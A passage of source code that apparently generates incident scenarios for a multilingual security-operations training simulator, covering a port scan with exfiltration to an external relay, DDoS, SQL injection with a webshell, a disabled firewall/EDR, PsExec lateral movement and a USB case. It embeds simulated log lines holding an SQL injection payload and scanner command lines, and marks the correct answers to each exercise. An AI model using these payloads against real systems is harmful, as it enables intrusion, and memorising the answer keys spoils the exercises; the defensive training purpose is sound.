          `检测到来自 ${ep.hostname} 的内网端口扫描与侦察活动`,
        ),
        summary: L(
          `Alat pemindai tak berizin netscan_cli.exe pada ${ep.hostname} memindai port TCP 22, 80, 443, 445, 3389 secara cepat ke seluruh subnet server (10.10.0.0/24).`,
          `Unauthorized scanner netscan_cli.exe on ${ep.hostname} rapidly probed TCP ports 22, 80, 443, 445, 3389 across the internal server subnet (10.10.0.0/24).`,
          `${ep.hostname} の未承認ツール netscan_cli.exe が社内サーバー帯 (10.10.0.0/24) へ高速ポートスキャンを実施中。`,
          `${ep.hostname} 上运行了未授权扫描工具 netscan_cli.exe，正对内网服务器网段 (10.10.0.0/24) 高频扫描高危端口。`,
        ),
        severity: 'High',
        urgency: 'Medium',
        difficulty: 'L1',
        ep,
        username: user.username,
        sourceIp: extIp,
        scopeAssets: [ep.hostname, 'Subnet 10.10.0.0/24'],
        iocs: ['netscan_cli.exe', 'TCP SYN Burst (22,445,3389)', extIp, 'EVT-5157'],
        requiresProcessKill: true,
        requiresIpBlock: true,
        requiresIsolate: false,
        rootCauseOptions: [
          {
            id: 'rc_ps_ok',
            label: L(
              `Aktivitas reconnaissance / port scanning tidak sah menggunakan netscan_cli.exe dari ${ep.hostname} ke subnet server.`,
              `Unauthorized port scanning & reconnaissance using netscan_cli.exe from ${ep.hostname} targeting internal servers.`,
              `${ep.hostname} から netscan_cli.exe による未承認ポートスキャン・偵察活動が実行された。`,
              `${ep.hostname} 使用未授权工具 netscan_cli.exe 对内网服务器网段发起端口扫描与信息侦察。`,
            ),
            correct: true,
          },
          {
            id: 'rc_ps_w1',
            label: L(
              'Koneksi normal klien ERP ke port 443.',
              'Normal ERP client HTTPS traffic on port 443.',
              'ERPクライアントの通常HTTPS通信。',
              'ERP 客户端的正常 443 端口通信。',
            ),
            correct: false,
          },
          {
            id: 'rc_ps_w2',
            label: L(
              'Layanan Print Spooler mencari printer MFP-01 di jaringan.',
              'Print Spooler discovering MFP-01 on the local LAN.',
              'プリントスプーラーによるMFP-01の自動検出。',
              '打印服务自动发现局域网内的 MFP-01 打印机。',
            ),
            correct: false,
          },
        ],
        timelineFirst: `[IDS/SIEM] Sequential TCP SYN port scan detected from ${ep.hostname} -> 10.10.0.0/24.`,
      }),
      siemEntries: [
        {
          timestamp: tMinus2,
          eventId: 'EVT-5157',
          category: 'network',
          severity: 'High',
          sourceIp: ep.ip,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            `320+ paket TCP SYN dalam 12 detik dari ${ep.hostname} ke port 22, 80, 445, 3389, 8080 (10.10.0.0/24).`,
            `320+ TCP SYN probes in 12s from ${ep.hostname} targeting ports 22, 80, 445, 3389, 8080 (10.10.0.0/24).`,
            `12秒間で320件以上のTCP SYNスキャンを ${ep.hostname} から社内サーバー帯へ検知。`,
            `12 秒内检测到来自 ${ep.hostname} 对内网高危端口的 320+ 次 TCP SYN 探测。`,
          ),
          incidentId: code,
        },
        {
          timestamp: officeTime,
          eventId: 'EVT-5156',
          category: 'network',
          severity: 'Medium',
          sourceIp: extIp,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            `Hasil pemindaian port dikirim keluar ke relay pengintaian ${extIp}:9001.`,
            `Reconnaissance scan results streamed outbound to external relay ${extIp}:9001.`,
            `スキャン結果が外部リレー ${extIp}:9001 へ送信されています。`,
            `扫描结果正外传至外部中继服务器 ${extIp}:9001。`,
          ),
          incidentId: code,
        },
      ],
      eventEntries: [
        {
          timestamp: officeTime,
          channel: 'Security',
          level: 'Warning',
          eventId: '5157',
          source: 'NusaFW-IDS',
          host: ep.hostname,
          deviceId: ep.deviceId,
          user: user.username,
          sourceIp: extIp,
          processName: 'netscan_cli.exe',
          pid,
          summary: L(
            `Proses unsigned netscan_cli.exe melakukan sweep port TCP pada VLAN Server.`,
            `Unsigned netscan_cli.exe performing TCP port sweep on Server VLAN.`,
            `未署名プロセス netscan_cli.exe がサーバーVLANへポートスイープを実行。`,
            `未签名进程 netscan_cli.exe 正在对服务器 VLAN 执行端口扫描。`,
          ),
          detail: L(
            `PID: ${pid} | Cmd: netscan_cli.exe -sS -p 22,80,443,445,3389 10.10.0.1-254 | Exfil Relay: ${extIp}:9001`,
            `PID: ${pid} | Cmd: netscan_cli.exe -sS -p 22,80,443,445,3389 10.10.0.1-254 | Exfil Relay: ${extIp}:9001`,
            `PID: ${pid} | コマンド: netscan_cli.exe -sS 10.10.0.1-254 | 送信先: ${extIp}:9001`,
            `PID: ${pid} | 命令行: netscan_cli.exe -sS 10.10.0.1-254 | 外传地址: ${extIp}:9001`,
          ),
          suspicious: true,
          collectedAsEvidence: false,
          incidentId: code,
        },
      ],
      process: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        pid,
        name: 'netscan_cli.exe',
        user: user.username,
        cpuPct: 27,
        memMb: 58,
        commandLine: 'netscan_cli.exe -sS -p 22,80,443,445,3389 10.10.0.1-254',
        signed: false,
        suspicious: true,
        status: 'Running',
        incidentId: code,
      },
      connection: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        processName: 'netscan_cli.exe',
        localPort: 58112,
        remoteIp: extIp,
        remotePort: 9001,
        domain: extDomain,
        protocol: 'TCP',
        bytesOutKb: 145,
        suspicious: true,
        status: 'Active',
        incidentId: code,
      },
    };
  }

  // ---------------------------------------------------------------------------
  // 12. DDOS SIMULATION DISRUPTING OFFICE SERVICES
  // ---------------------------------------------------------------------------
  if (preset === 'ddos_sim') {
    const { ep, user } = pickTargetEndpoint(endpoints, users, busyDeviceIds, ['finance_pc_03', 'finance_pc_01']);
    return {
      incident: baseCase({
        title: L(
          `Serangan DDoS SYN/HTTP Flood Mengganggu Layanan ERP (10.10.0.15)`,
          `DDoS SYN/HTTP Flood Disrupting Corporate ERP Gateway (10.10.0.15)`,
          `社内ERPゲートウェイへのDDoS (SYN/HTTPフラッド) 攻撃検知`,
          `DDoS SYN/HTTP 洪水攻击导致公司 ERP 服务中断 (10.10.0.15)`,
        ),
        summary: L(
          `Lonjakan 18.400 req/detik dari klaster botnet ${extIp} membanjiri gateway ERP & portal kantor, menyebabkan timeout pada ${ep.hostname} dan seluruh departemen Finance.`,
          `A volumetric surge of 18,400 req/sec from botnet cluster ${extIp} is flooding the corporate ERP gateway, causing timeouts across ${ep.hostname} and Finance.`,
          `ボットネット ${extIp} からの毎秒18,400件のフラッドにより社内ERPゲートウェイが遅延・タイムアウト中。`,
          `来自僵尸网络节点 ${extIp} 的每秒 18,400 次请求洪水正淹没公司 ERP 网关，导致 ${ep.hostname} 与财务部业务超时。`,
        ),
        severity: 'Critical',
        urgency: 'Critical',
        difficulty: 'L3',
        ep,
        username: user.username,
        sourceIp: extIp,
        scopeAssets: ['ERP-GW (10.10.0.15)', ep.hostname, 'Perimeter Firewall'],
        iocs: [extIp, 'SYN/HTTP Flood (18.4k rps)', 'TCP/443 Saturation', 'EVT-5159'],
        recommendEscalate: true,
        requiresIpBlock: true,
        requiresIsolate: false,
        rootCauseOptions: [
          {
            id: 'rc_ddos_ok',
            label: L(
              `Serangan DDoS SYN/HTTP Flood dari sumber ${extIp} membanjiri kapasitas koneksi gateway layanan kantor.`,
              `Volumetric DDoS SYN/HTTP flood originating from ${extIp} saturated the corporate service gateway.`,
              `${extIp} からのDDoS (SYN/HTTPフラッド) により社内サービスゲートウェイの接続帯域が飽和した。`,
              `来自 ${extIp} 的大流量 DDoS SYN/HTTP 洪水攻击耗尽了公司服务网关的连接资源。`,
            ),
            correct: true,
          },
          {
            id: 'rc_ddos_w1',
            label: L(
              'Kabel power PSU workstation Finance longgar.',
              'Loose PSU power cable on Finance workstation.',
              '経理PCの電源ケーブル接触不良。',
              '财务电脑电源线松动。',
            ),
            correct: false,
          },
          {
            id: 'rc_ddos_w2',
            label: L(
              'Antrean print spooler printer MFP-01 penuh.',
              'MFP-01 Print Spooler queue overflow.',
              '複合機MFP-01の印刷キュー詰まり。',
              'MFP-01 打印机队列堵塞。',
            ),
            correct: false,
          },
        ],
        timelineFirst: `[Perimeter/SIEM] Volumetric DDoS flood (18.4k rps) from ${extIp} impacting ERP Gateway.`,
      }),
      siemEntries: [
        {
          timestamp: tMinus2,
          eventId: 'EVT-5159',
          category: 'network',
          severity: 'Critical',
          sourceIp: extIp,
          targetHost: 'ERP-GW-01',
          targetDeviceId: ep.deviceId,
          user: 'PERIMETER_FW',
          summary: L(
            `Ambang DDoS terlampaui: 18.400 SYN/HTTP req/s dari ${extIp} (${extGeo}) menuju 10.10.0.15:443!`,
            `DDoS Threshold Exceeded: 18,400 SYN/HTTP req/s from ${extIp} (${extGeo}) hitting 10.10.0.15:443!`,
            `DDoS閾値超過: ${extIp} から 10.10.0.15:443 へ毎秒18,400件のフラッド！`,
            `超过 DDoS 阈值：来自 ${extIp} (${extGeo}) 向 10.10.0.15:443 发起 18,400 次/秒洪水请求！`,
          ),
          incidentId: code,
        },
      ],
      eventEntries: [
        {
          timestamp: officeTime,
          channel: 'System',
          level: 'Critical',
          eventId: '4227',
          source: 'TCPIP-Perimeter',
          host: ep.hostname,
          deviceId: ep.deviceId,
          user: 'SYSTEM',
          sourceIp: extIp,
          summary: L(
            'TCP/IP connection table jenuh (98%) akibat banjir paket setengah-terbuka (SYN Flood).',
            'TCP/IP connection table saturated (98%) due to half-open SYN flood.',
            'ハーフオープンSYNフラッドによりTCP/IP接続テーブルが98%飽和。',
            '由于半开 SYN 洪水攻击，TCP/IP 连接表已饱和至 98%。',
          ),
          detail: L(
            `Top Flood Source: ${extIp} (${extGeo}) | Target: erp.nusantara.local:443 | Mitigation: Block flood IP in Firewall & escalate DDoS rate-limit to L2 SOC.`,
            `Top Flood Source: ${extIp} (${extGeo}) | Target: erp.nusantara.local:443 | Mitigation: Block flood IP in Firewall & escalate DDoS rate-limit to L2 SOC.`,
            `主攻撃元: ${extIp} | 対象: erp.nusantara.local:443 | FWで攻撃IPを遮断しL2 SOCへエスカレーション推奨。`,
            `主要攻击源: ${extIp} | 目标: erp.nusantara.local:443 | 请在防火墙封禁攻击源并升级至 L2 SOC。`,
          ),
          suspicious: true,
          collectedAsEvidence: false,
          incidentId: code,
        },
      ],
      connection: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        processName: 'Perimeter-WAF (Flood)',
        localPort: 443,
        remoteIp: extIp,
        remotePort: 50912,
        domain: `botnet-flood-${extIp.split('.')[3]}.xyz`,
        protocol: 'HTTPS',
        bytesOutKb: 18400,
        suspicious: true,
        status: 'Active',
        incidentId: code,
      },
    };
  }

  // ---------------------------------------------------------------------------
  // 13. WEB APPLICATION ATTACK SIMULATION (SQLi / WEBSHELL)
  // ---------------------------------------------------------------------------
  if (preset === 'webapp_attack') {
    const { ep, user } = pickTargetEndpoint(endpoints, users, busyDeviceIds, ['marketing_pc_03', 'finance_pc_03']);
    return {
      incident: baseCase({
        title: L(
          `Serangan Web App (SQL Injection & Webshell) pada Portal Internal`,
          `Web App Attack (SQL Injection & Webshell Drop) on Internal Portal`,
          `社内ポータルへのWebアプリ攻撃 (SQLインジェクション＆Webshell)`,
          `内部门户遭遇 Web 应用攻击（SQL 注入与 Webshell 上传）`,
        ),
        summary: L(
          `WAF mencatat payload SQL Injection ("' OR 1=1 UNION SELECT--") dari ${extIp} yang diikuti unggahan webshell cmd_portal.aspx pada host portal (${ep.hostname}).`,
          `WAF logged SQL Injection payloads ("' OR 1=1 UNION SELECT--") from ${extIp} followed by a webshell drop cmd_portal.aspx on portal host (${ep.hostname}).`,
          `WAFが ${extIp} からのSQLi攻撃とWebshell (cmd_portal.aspx) 設置を検知しました。`,
          `WAF 拦截并记录了来自 ${extIp} 的 SQL 注入载荷，随后目标门户主机 (${ep.hostname}) 被植入 Webshell (cmd_portal.aspx)。`,
        ),
        severity: 'Critical',
        urgency: 'High',
        difficulty: 'L2',
        ep,
        username: user.username,
        sourceIp: extIp,
        scopeAssets: ['portal.nusantara.local', ep.hostname, 'cmd_portal.aspx'],
        iocs: [extIp, "' OR 1=1 UNION SELECT--", 'cmd_portal.aspx', 'EVT-8001'],
        requiresQuarantine: true,
        requiresIpBlock: true,
        requiresIsolate: true,
        rootCauseOptions: [
          {
            id: 'rc_web_ok',
            label: L(
              `Eksploitasi SQL Injection & unggahan webshell ilegal (cmd_portal.aspx) dari IP penyerang ${extIp}.`,
              `SQL Injection exploitation & unauthorized webshell upload (cmd_portal.aspx) from attacker IP ${extIp}.`,
              `攻撃元IP ${extIp} によるSQLインジェクションと不正Webshell設置。`,
              `攻击者 IP ${extIp} 利用 SQL 注入漏洞并上传了恶意 Webshell (cmd_portal.aspx)。`,
            ),
            correct: true,
          },
          {
            id: 'rc_web_w1',
            label: L(
              'Kueri laporan bulanan normal dari staf Finance.',
              'Normal monthly report SQL query from Finance staff.',
              '経理スタッフによる通常の月次レポート検索。',
              '财务人员的常规月度报表查询。',
            ),
            correct: false,
          },
          {
            id: 'rc_web_w2',
            label: L(
              'Pembaruan tema CSS portal intranet oleh tim Marketing.',
              'Intranet portal CSS theme update by Marketing team.',
              'マーケティング部によるイントラネットCSS更新。',
              '市场部更新内网门户样式文件。',
            ),
            correct: false,
          },
        ],
        timelineFirst: `[WAF/SIEM] SQLi payload & webshell upload cmd_portal.aspx detected from ${extIp}.`,
      }),
      siemEntries: [
        {
          timestamp: tMinus2,
          eventId: 'EVT-8001',
          category: 'network',
          severity: 'High',
          sourceIp: extIp,
          targetHost: 'portal.nusantara.local',
          targetDeviceId: ep.deviceId,
          user: 'IIS_APPPOOL',
          summary: L(
            `WAF SQLi Alert: POST /login?user=' OR 1=1 UNION SELECT password FROM users-- dari ${extIp}.`,
            `WAF SQLi Alert: POST /login?user=' OR 1=1 UNION SELECT password FROM users-- from ${extIp}.`,
            `WAF SQLi検知: ${extIp} からログイン画面へSQLインジェクション試行。`,
            `WAF SQL 注入告警：来自 ${extIp} 对登录接口发起 UNION SELECT 注入攻击。`,
          ),
          incidentId: code,
        },
        {
          timestamp: officeTime,
          eventId: 'EVT-1116',
          category: 'malware',
          severity: 'Critical',
          sourceIp: extIp,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: 'IIS_APPPOOL',
          summary: L(
            'Webshell berbahaya cmd_portal.aspx terdeteksi di direktori wwwroot\\uploads.',
            'Malicious webshell cmd_portal.aspx detected in wwwroot\\uploads directory.',
            'wwwroot\\uploads に悪性Webshell (cmd_portal.aspx) が設置されました。',
            '在 wwwroot\\uploads 目录检测到恶意 Webshell 文件 cmd_portal.aspx。',
          ),
          incidentId: code,
        },
      ],
      eventEntries: [
        {
          timestamp: officeTime,
          channel: 'Application',
          level: 'Critical',
          eventId: '8001',
          source: 'NusaWAF-WebEngine',
          host: ep.hostname,
          deviceId: ep.deviceId,
          user: 'IIS_APPPOOL',
          sourceIp: extIp,
          sha256: sha,
          summary: L(
            `Unggahan skrip eksekusi jarak jauh cmd_portal.aspx melalui celah upload portal.`,
            `Remote code execution webshell cmd_portal.aspx dropped via portal upload flaw.`,
            `ポータルのアップロード脆弱性経由で cmd_portal.aspx が配置されました。`,
            `通过门户上传漏洞写入远程命令执行脚本 cmd_portal.aspx。`,
          ),
          detail: L(
            `Attacker IP: ${extIp} | File: C:\\inetpub\\wwwroot\\uploads\\cmd_portal.aspx | SHA-256: ${sha}`,
            `Attacker IP: ${extIp} | File: C:\\inetpub\\wwwroot\\uploads\\cmd_portal.aspx | SHA-256: ${sha}`,
            `攻撃元: ${extIp} | ファイル: wwwroot\\uploads\\cmd_portal.aspx | SHA-256: ${sha}`,
            `攻击者 IP: ${extIp} | 文件: wwwroot\\uploads\\cmd_portal.aspx | SHA-256: ${sha}`,
          ),
          suspicious: true,
          collectedAsEvidence: false,
          incidentId: code,
        },
      ],
      malware: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        threatName: 'Webshell.ASPX.CmdExec',
        filePath: 'C:\\inetpub\\wwwroot\\uploads\\cmd_portal.aspx',
        sha256: sha,
        severity: 'Critical',
        detectedAt: officeTime,
        status: 'Active',
        incidentId: code,
      },
      connection: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        processName: 'w3wp.exe',
        localPort: 443,
        remoteIp: extIp,
        remotePort: 54321,
        domain: extDomain,
        protocol: 'HTTPS',
        bytesOutKb: 490,
        suspicious: true,
        status: 'Active',
        incidentId: code,
      },
    };
  }

  // ---------------------------------------------------------------------------
  // 14. FIREWALL OR ENDPOINT SECURITY MISCONFIGURATION
  // ---------------------------------------------------------------------------
  if (preset === 'sec_misconfig') {
    const { ep, user } = pickTargetEndpoint(endpoints, users, busyDeviceIds, ['finance_pc_01', 'hrd_pc_02', 'marketing_pc_04']);
    return {
      incident: baseCase({
        title: L(
          `Misconfiguration Kritis: Firewall & EDR Shield Mati di ${ep.hostname}`,
          `Critical Misconfiguration: Firewall & EDR Shield Disabled on ${ep.hostname}`,
          `重大な構成不備: ${ep.hostname} のファイアウォールとEDR保護が無効`,
          `严重安全配置错误：${ep.hostname} 防火墙与 EDR 防护被关闭`,
        ),
        summary: L(
          `Perubahan kebijakan lokal mematikan Host Firewall (NusaFW), menonaktifkan EDR Real-Time Shield, dan membuka port berisiko TCP/3389 pada ${ep.hostname}. Perbaiki langsung di Endpoint Security -> Keamanan Host!`,
          `A local policy drift disabled Host Firewall (NusaFW), turned off EDR Real-Time Shield, and exposed TCP/3389 on ${ep.hostname}. Remediate directly in Endpoint Security -> Host Security!`,
          `${ep.hostname} で設定変更によりFWとEDR保護が停止しTCP/3389が開放されました。EDRの「ホスト設定」から修復してください！`,
          `策略偏移导致 ${ep.hostname} 的主机防火墙与 EDR 实时防护关闭，并暴露了 TCP/3389 端口。请前往“终端安全 -> 主机安全配置”直接修复！`,
        ),
        severity: 'High',
        urgency: 'High',
        difficulty: 'L1',
        ep,
        username: user.username,
        sourceIp: ep.ip,
        scopeAssets: [ep.hostname, 'NusaFW Policy', 'NusaShield EDR'],
        iocs: ['EVT-4948', 'EVT-7036', 'TCP/3389 Exposed', 'EDR-SHIELD-OFF'],
        requiresConfigFix: true,
        requiresIsolate: false,
        rootCauseOptions: [
          {
            id: 'rc_cfg_ok',
            label: L(
              `Misconfiguration keamanan pada ${ep.hostname}: Firewall & EDR Real-Time Shield nonaktif serta port TCP/3389 terbuka tanpa batasan.`,
              `Security misconfiguration on ${ep.hostname}: Host Firewall & EDR Shield disabled with unrestricted TCP/3389 exposed.`,
              `${ep.hostname} のセキュリティ構成不備（FW/EDR無効およびTCP/3389開放）。`,
              `${ep.hostname} 存在安全配置错误：防火墙与 EDR 防护被禁用且暴露了高危端口 TCP/3389。`,
            ),
            correct: true,
          },
          {
            id: 'rc_cfg_w1',
            label: L(
              'Ransomware telah mengenkripsi seluruh partisi sistem workstation.',
              'Ransomware has encrypted the entire workstation system partition.',
              'ランサムウェアにより端末全体が暗号化された。',
              '勒索软件已加密整个系统分区。',
            ),
            correct: false,
          },
          {
            id: 'rc_cfg_w2',
            label: L(
              'Serangan DDoS dari internet memutus kabel LAN workstation.',
              'External DDoS attack physically disconnected the LAN cable.',
              '外部DDoS攻撃によりLANケーブルが切断された。',
              '外部 DDoS 攻击导致网线物理断开。',
            ),
            correct: false,
          },
        ],
        timelineFirst: `[Compliance/SIEM] Security config drift detected on ${ep.hostname} (Firewall/EDR disabled).`,
      }),
      siemEntries: [
        {
          timestamp: tMinus2,
          eventId: 'EVT-4948',
          category: 'policy',
          severity: 'High',
          sourceIp: ep.ip,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            `Aturan firewall inbound pada ${ep.hostname} dihapus & port TCP/3389 dibuka untuk semua subnet!`,
            `Inbound firewall profile on ${ep.hostname} cleared & TCP/3389 exposed to all subnets!`,
            `${ep.hostname} のファイアウォール規則が削除されTCP/3389が全開放されました！`,
            `${ep.hostname} 入站防火墙规则被清除，TCP/3389 对所有网段开放！`,
          ),
          incidentId: code,
        },
        {
          timestamp: officeTime,
          eventId: 'EVT-7036',
          category: 'policy',
          severity: 'High',
          sourceIp: ep.ip,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: 'SYSTEM',
          summary: L(
            `Layanan NusaShield Real-Time Protection berhenti secara tidak wajar di ${ep.hostname}.`,
            `NusaShield Real-Time Protection service entered Stopped state unexpectedly on ${ep.hostname}.`,
            `${ep.hostname} のNusaShieldリアルタイム保護サービスが予期せず停止しました。`,
            `${ep.hostname} 的 NusaShield 实时防护服务意外停止。`,
          ),
          incidentId: code,
        },
      ],
      eventEntries: [
        {
          timestamp: officeTime,
          channel: 'System',
          level: 'Error',
          eventId: '7036',
          source: 'Service Control Manager',
          host: ep.hostname,
          deviceId: ep.deviceId,
          user: 'SYSTEM',
          summary: L(
            `NusaFW Firewall & NusaShield EDR Shield berubah menjadi DISABLED di ${ep.hostname}.`,
            `NusaFW Firewall & NusaShield EDR Shield transitioned to DISABLED on ${ep.hostname}.`,
            `${ep.hostname} のNusaFWとEDR保護が無効状態へ変化しました。`,
            `${ep.hostname} 的防火墙与 EDR 实时防护状态变更为已禁用。`,
          ),
          detail: L(
            `Host: ${ep.hostname} (${ep.ip}) | Open Risky Ports: TCP/3389 (RDP) | Fix: Open Endpoint Security -> Host Security to re-enable Firewall, EDR & close risky ports.`,
            `Host: ${ep.hostname} (${ep.ip}) | Open Risky Ports: TCP/3389 (RDP) | Fix: Open Endpoint Security -> Host Security to re-enable Firewall, EDR & close risky ports.`,
            `修復方法: エンドポイント保護 → ホスト設定からFW・EDR再有効化と危険ポート閉鎖を実施。`,
            `修复方式：打开“终端安全 -> 主机安全配置”重新启用防火墙、EDR 并关闭高危端口。`,
          ),
          suspicious: true,
          collectedAsEvidence: false,
          incidentId: code,
        },
      ],
      configTamper: {
        deviceId: ep.deviceId,
        disableFirewall: true,
        disableEdr: true,
        exposePort: 'TCP/3389 (RDP)',
      },
    };
  }

  // ---------------------------------------------------------------------------
  // 15. ATTACK TARGETING FILE SERVER / MAIL SERVER / INTERNAL ERP (LATERAL)
  // ---------------------------------------------------------------------------
  if (preset === 'lateral_erp') {
    const { ep, user } = pickTargetEndpoint(endpoints, users, busyDeviceIds, ['finance_pc_03', 'finance_pc_02', 'hrd_pc_01']);
    const pivotIp = chain?.context.originHost ? '10.20.4.11' : '10.20.4.11';
    const targetSrv = pick([
      { host: 'NAS-01.nusantara.local', ip: '10.10.0.20', svc: 'File Server (SMB/445)' },
      { host: 'MAIL-01.nusantara.co.id', ip: '10.10.0.25', svc: 'Mail Server (SMTP/IMAP)' },
      { host: 'ERP-01.nusantara.local', ip: '10.10.0.15', svc: 'Finance ERP Server' },
    ]);
    return {
      incident: baseCase({
        title: L(
          `Serangan Server Internal (${targetSrv.svc}) & Lateral PsExec di ${ep.hostname}`,
          `Internal Server Attack (${targetSrv.svc}) & Lateral PsExec on ${ep.hostname}`,
          `社内サーバー攻撃 (${targetSrv.svc}) ＆ ${ep.hostname} でのPsExec横展開`,
          `内网服务器攻击 (${targetSrv.svc}) 与 ${ep.hostname} 横向移动`,
        ),
        summary: L(
          `Layanan remote psexesvc.exe diinstal melalui SMB/445 dari host pivot ${pivotIp} menuju ${ep.hostname} untuk membajak akses ke ${targetSrv.host} (${targetSrv.ip}).`,
          `Remote service psexesvc.exe was deployed over SMB/445 from pivot host ${pivotIp} onto ${ep.hostname} attempting to compromise ${targetSrv.host} (${targetSrv.ip}).`,
          `侵害端末 ${pivotIp} からSMB/445経由で ${ep.hostname} に psexesvc.exe が導入され ${targetSrv.host} を標的としています。`,
          `受感染跳板机 ${pivotIp} 通过 SMB/445 在 ${ep.hostname} 远程植入 psexesvc.exe，企图进一步入侵 ${targetSrv.host} (${targetSrv.ip})。`,
        ),
        severity: 'Critical',
        urgency: 'Critical',
        difficulty: 'L3',
        ep,
        username: user.username,
        sourceIp: pivotIp,
        scopeAssets: [ep.hostname, targetSrv.host, `Pivot ${pivotIp}`],
        iocs: [pivotIp, 'psexesvc.exe', 'TCP/445 SMB', targetSrv.host, 'EVT-7045'],
        recommendEscalate: true,
        requiresIpBlock: true,
        requiresProcessKill: true,
        requiresIsolate: true,
        rootCauseOptions: [
          {
            id: 'rc_lat_correct',
            label: L(
              `Pergerakan lateral SMB (TCP/445) memakai psexesvc.exe dari ${pivotIp} ke ${ep.hostname} menargetkan ${targetSrv.host}.`,
              `SMB lateral movement (TCP/445) deploying psexesvc.exe from ${pivotIp} onto ${ep.hostname} targeting ${targetSrv.host}.`,
              `${pivotIp} から ${ep.hostname} へのSMB(445)横展開により ${targetSrv.host} を標的とした攻撃。`,
              `来自 ${pivotIp} 通过 SMB (445) 向 ${ep.hostname} 投放 psexesvc.exe 进行横向移动以攻击 ${targetSrv.host}。`,
            ),
            correct: true,
          },
          {
            id: 'rc_lat_wrong1',
            label: L(
              'Pembaruan lisensi rutin NusantaraERP oleh tim IT Support.',
              'Scheduled NusantaraERP license update pushed by IT Support.',
              'ITサポートによる定期NusantaraERPライセンス更新。',
              'IT 支持团队推送的常规 NusantaraERP 许可更新。',
            ),
            correct: false,
          },
          {
            id: 'rc_lat_wrong2',
            label: L(
              'Suhu CPU workstation tinggi menyebabkan restart layanan otomatis.',
              'High CPU temperature triggered an automatic service restart.',
              'CPU高温によるサービスの自動再起動。',
              'CPU 温度过高导致服务自动重启。',
            ),
            correct: false,
          },
        ],
        timelineFirst: `[SIEM] Lateral movement (EVT-7045) from ${pivotIp} targeting ${targetSrv.host} via ${ep.hostname}.`,
      }),
      siemEntries: [
        {
          timestamp: tMinus2,
          eventId: 'EVT-7045',
          category: 'policy',
          severity: 'Critical',
          sourceIp: pivotIp,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            `Instalasi layanan remote psexesvc.exe dari ${pivotIp} menuju ${ep.hostname} (target: ${targetSrv.host}).`,
            `Suspicious remote service psexesvc.exe installed from ${pivotIp} onto ${ep.hostname} (targeting ${targetSrv.host}).`,
            `${pivotIp} から ${ep.hostname} へ不正リモートサービス psexesvc.exe を導入 (${targetSrv.host} 標的)。`,
            `检测到来自 ${pivotIp} 在 ${ep.hostname} 远程安装 psexesvc.exe（目标：${targetSrv.host}）。`,
          ),
          incidentId: code,
        },
        {
          timestamp: officeTime,
          eventId: 'EVT-4648',
          category: 'auth',
          severity: 'High',
          sourceIp: pivotIp,
          targetHost: targetSrv.host,
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            `Percobaan login kredensial eksplisit lintas VLAN menuju ${targetSrv.host} (${targetSrv.ip}).`,
            `Explicit credential relay attempt across VLANs targeting ${targetSrv.host} (${targetSrv.ip}).`,
            `${targetSrv.host} に対するVLAN越えの明示的資格情報ログオン試行。`,
            `检测到针对 ${targetSrv.host} (${targetSrv.ip}) 的跨 VLAN 显式凭据登录尝试。`,
          ),
          incidentId: code,
        },
      ],
      eventEntries: [
        {
          timestamp: officeTime,
          channel: 'System',
          level: 'Critical',
          eventId: '7045',
          source: 'Service Control Manager',
          host: ep.hostname,
          deviceId: ep.deviceId,
          user: 'SYSTEM',
          sourceIp: pivotIp,
          processName: 'psexesvc.exe',
          pid,
          summary: L(
            `Layanan baru terinstal: PSEXESVC (C:\\NusaOS\\psexesvc.exe) melalui SMB/445.`,
            `New service installed: PSEXESVC (C:\\NusaOS\\psexesvc.exe) via SMB/445.`,
            `新規サービス PSEXESVC がSMB/445経由でインストールされました。`,
            `通过 SMB/445 安装了新服务：PSEXESVC (C:\\NusaOS\\psexesvc.exe)。`,
          ),
          detail: L(
            `Cross-VLAN Lateral Movement: Source ${pivotIp} -> ${ep.hostname} (${ep.ip}:445) -> Target Service: ${targetSrv.host} (${targetSrv.ip}).`,
            `Cross-VLAN Lateral Movement: Source ${pivotIp} -> ${ep.hostname} (${ep.ip}:445) -> Target Service: ${targetSrv.host} (${targetSrv.ip}).`,
            `VLAN間横展開: ${pivotIp} -> ${ep.hostname} -> 標的: ${targetSrv.host} (${targetSrv.ip})。`,
            `跨 VLAN 横向移动：${pivotIp} -> ${ep.hostname} -> 目标服务: ${targetSrv.host} (${targetSrv.ip})。`,
          ),
          suspicious: true,
          collectedAsEvidence: false,
          incidentId: code,
        },
      ],
      process: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        pid,
        name: 'psexesvc.exe',
        user: 'SYSTEM',
        cpuPct: 24,
        memMb: 78,
        commandLine: `C:\\NusaOS\\psexesvc.exe --relay ${targetSrv.ip}`,
        signed: false,
        suspicious: true,
        status: 'Running',
        incidentId: code,
      },
      connection: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        processName: 'psexesvc.exe',
        localPort: 445,
        remoteIp: pivotIp,
        remotePort: 53412,
        domain: 'pivot-host.nusantara.local',
        protocol: 'SMB',
        bytesOutKb: 920,
        suspicious: true,
        status: 'Active',
        incidentId: code,
      },
    };
  }

  // ---------------------------------------------------------------------------
  // 16. SUSPICIOUS USB DEVICE
  // ---------------------------------------------------------------------------
  if (preset === 'suspicious_usb') {
    const { ep, user } = pickTargetEndpoint(endpoints, users, busyDeviceIds);
    return {
      incident: baseCase({
        title: L(
          `Perangkat USB Mencurigakan & Payload Autorun di ${ep.hostname}`,
          `Suspicious Unauthorized USB Drive & Payload on ${ep.hostname}`,
          `${ep.hostname} で不審なUSBデバイスとAutorunペイロード検知`,
          `${ep.hostname} 接入可疑未授权 USB 设备并触发恶意脚本`,
        ),
        summary: L(
          `Flashdisk tak dikenal (VID_0781&PID_5567 "Promo_Vendor_2026") dicolokkan ke ${ep.hostname}, memicu skrip tersembunyi usb_loader.vbs. Karantina file, hentikan proses, dan blokir/cabut perangkat USB di EDR!`,
